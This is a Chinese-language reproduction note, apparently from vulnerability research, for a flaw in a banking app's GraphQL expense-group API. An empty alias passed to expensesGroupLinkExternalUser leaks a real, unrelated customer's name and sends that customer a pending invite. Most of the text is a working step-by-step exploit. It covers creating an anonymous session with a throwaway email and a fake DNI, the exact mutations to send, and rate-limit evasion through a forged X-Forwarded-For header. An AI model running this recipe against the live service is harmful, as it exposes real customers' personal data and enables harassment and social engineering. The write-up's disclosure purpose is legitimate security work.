# BruSplit GraphQL expensesGroupLinkExternalUser 空 alias → 非本主体真实客户姓名回显 + PENDING 邀请

## 结论

`expensesGroupLinkExternalUser(alias: "", groupId, memberId)` 在攻击者**自己新建**的组内被接受，
服务端把空 alias 解析成一名与本会话无关的真实客户，导致：

1. 该组 `members` 里回显这名真实客户的 `firstName` / `lastName`（PII）；
2. 同时以 `status: PENDING` + `pendingInvite: <uuid>` 的形式向该真实用户生成一条组邀请。

调用者无需任何特权，只要一枚匿名自助合成的 dummy 零售会话。

## 前置条件

- 任意一枚匿名合成的 dummy 零售会话（`sessionToken`）。
  获取路径（详见同库条目 `brubank-endpoint1-signup-token-to-pii-sessiontoken`）：
  `GET /startup?email=<新 Guerrilla Mail 邮箱>` → `POST /startup/dni {dni:<8 位非客户>, canApplyOnboardingLite:false}`
  → `POST /signup` 消费 ONBOARDING token，响应里拿 `sessionToken`。
- 该会话自带 dummy 账户：`user { accounts { id: dummyAccount, cbu: dummyCBU, currency: ARS } }`。
- 入口：`POST https://endpoint1.<domain>/graphql`
- 认证头是**裸** `authorization: <sessionToken>`，无 `Bearer` 前缀。
- 必须直连：`curl --noproxy '*'`，Python `requests(trust_env=False)`。走系统代理会拿到代理页造成假 200。
- 限速 ≥3s/请求；遇 `429 code52` 给每个请求加 `X-Forwarded-For: <任意单 IP>`。

## 复现步骤

统一 header：

```
POST /graphql HTTP/1.1
Host: endpoint1.<domain>
content-type: application/json
authorization: <SESSION_TOKEN>
```

### 1) 自建测试组

```json
{"query":"mutation m { createExpensesGroup(name: \"artexS29\", description: \"contacts-test\") }"}
```

→ `200 {"data":{"createExpensesGroup":"<GROUP_UUID>"}}`

### 2) 加入一个合法外部成员，取得可用 memberId

```json
{"query":"mutation M($g: ID!, $i: [String!], $e: [String!]) { expensesGroupInviteUsers(groupId: $g, internalUsers: $i, externalUsers: $e) }",
 "variables":{"g":"<GROUP_UUID>","i":[],"e":["attacker-ext1@example.com"]}}
```

→ `200 {"data":{"expensesGroupInviteUsers":null}}`；随后 `expensesGroup` 的 meta 里出现外部成员
`{"id":"<EXT_MEMBER_UUID>","status":"EXTERNAL_MEMBER"}`。

### 3) 记录基线（这一步不能省）

```json
{"query":"query q($g: ID!) { expensesGroup(groupId: $g) { id name members { id self status pendingInvite firstName lastName } health { currency debt health } } }",
 "variables":{"g":"<GROUP_UUID>"}}
```

→ `members = [<自己, self=true, ADMIN>, attacker-ext1@example.com(EXTERNAL_MEMBER), attacker-ext2@example.com(EXTERNAL_MEMBER)]`，
**不含任何真实姓名**。

### 4) 空 alias 触发

```json
{"query":"mutation M($a: String!, $g: String!, $m: String!) { expensesGroupLinkExternalUser(alias: $a, groupId: $g, memberId: $m) }",
 "variables":{"a":"","g":"<GROUP_UUID>","m":"<EXT_MEMBER_UUID>"}}
```

→ `200 {"data":{"expensesGroupLinkExternalUser":null}}`
（返回 null 是常态，**不是**判据）。

### 5) 复读 meta 取判据

重发第 3 步同一条 query，`members` 新增：

```json
{"firstName":"<REAL_CUSTOMER_NAME>","lastName":"<REAL_CUSTOMER_LASTNAME>",
 "id":"<NEW_MEMBER_UUID>","status":"PENDING",
 "pendingInvite":"<INVITE_UUID>","self":false}
```

该姓名与两枚测试会话主体（DNI 34977865 的 dummy 身份、另一 dummy 会话）均无关，
且此成员在基线中不存在 → 判定为「非本主体真实客户 PII 回显 + 真实用户被邀请入组」。

## 判据（按强度排序）

1. **meta 前后 members 差异**：新出现 `status=PENDING`、`self=false`、`pendingInvite` 非空且 `firstName/lastName` 有值 —— 唯一有效判据。
2. 新成员姓名 ≠ 任一测试会话主体姓名 —— 排除「服务端把自己解析出来」的误判。
3. `expensesGroupLinkExternalUser` 返回 `data: null` —— 只说明调用被接受，单凭它不能判成立。

## 失败时的常见原因

1. `alias` 传了非空邮箱 → 走的是「外部邮箱成员」路径，不会回填真实用户。
2. 在他人组内调用 → `code111`（No tenés permiso）/ `code1005`（No es miembro）。必须在**自己新建**的组里做。
3. `memberId` 不是该组的 `EXTERNAL_MEMBER` → 参数校验错误。
4. `alias` 传 `null` 而不是空串（变量类型 `String!`）→ GraphQL 参数错误；必须是 `""`。
5. 只在调用后看 mutation 返回值、不对比 meta → 完全看不到效果。
6. 本机走系统代理 → 拿到代理 HTML，假 200。

## 影响与注意事项

- 泄露的是真实客户姓名（PII）；同时向真实用户投递一条组邀请通知，可用于骚扰/社工铺垫。
- 不涉及资金读写；破坏性低（只新增一名 PENDING 成员，可留在观察组里）。
- 复现样本数 1；第二次空 alias 复测因预算耗尽未执行，若要用于对外报告建议补 2–3 次样本并记录起始/结束成员快照。
- 真客户姓名、DNI 等属于 PII，落库与对外沟通一律脱敏。